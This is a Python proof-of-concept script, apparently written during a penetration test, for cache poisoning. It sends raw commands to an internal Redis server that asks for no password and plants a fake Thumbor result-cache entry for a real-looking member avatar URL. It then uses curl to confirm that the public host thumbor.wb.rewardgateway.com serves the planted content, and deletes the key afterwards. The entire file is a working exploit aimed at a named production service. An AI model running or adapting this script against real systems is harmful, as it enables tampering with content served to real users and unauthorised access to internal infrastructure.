#!/usr/bin/env python3
# i31589 r7: poison a result key and verify it is served via PUBLIC thumbor.wb.rewardgateway.com (ALB)
import socket, time, random, json, subprocess, ssl

def sh(c, t=25):
    try:
        return subprocess.run(c, shell=True, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, timeout=t).stdout.decode('utf8', 'replace')
    except Exception as e:
        return 'ERR ' + repr(e)

def rc_cmd(*args):
    s = socket.create_connection(('172.16.1.46', 6379), timeout=4); s.settimeout(5)
    out = b'*%d\r\n' % len(args)
    for a in args:
        if isinstance(a, str): a = a.encode()
        out += b'$%d\r\n%s\r\n' % (len(a), a)
    s.sendall(out); time.sleep(0.2)
    d = s.recv(4000); s.close(); return d

rand = ''.join(random.choices('abcdef0123456789', k=6))
src = 'https://wellbeing-production.s3.eu-west-1.amazonaws.com/members/avatars/2026-12-23/04-30-43-329_826c0abf-8b5f-4f03-8c30-1de11373f748'
P = '/unsafe/137x137/%s' % src
key = 'result:' + P
payload = ('PUBLIC_POISON_%s' % rand).encode()
print('P', P, flush=True)
print('SET', rc_cmd('SET', key, payload, 'EX', '300'), flush=True)
print('EXISTS', rc_cmd('EXISTS', key), flush=True)

print('== localhost ==', flush=True)
out = sh("curl -sS -m 20 -D - 'http://127.0.0.1%s' -H 'Host: thumbor.wb.rewardgateway.com' | head -c 600" % P)
print(out[:900], flush=True)

print('== public (via container egress) ==', flush=True)
out2 = sh("curl -sk -m 25 -D - 'https://thumbor.wb.rewardgateway.com%s' | head -c 600" % P)
print(out2[:900], flush=True)

print('== public again (second call) ==', flush=True)
out3 = sh("curl -sk -m 25 -o /dev/null -w 'code=%{http_code} ct=%{content_type} len=%{size_download}\\n' 'https://thumbor.wb.rewardgateway.com%s'" % P)
print(out3[:300], flush=True)

print('DEL', rc_cmd('DEL', key), flush=True)
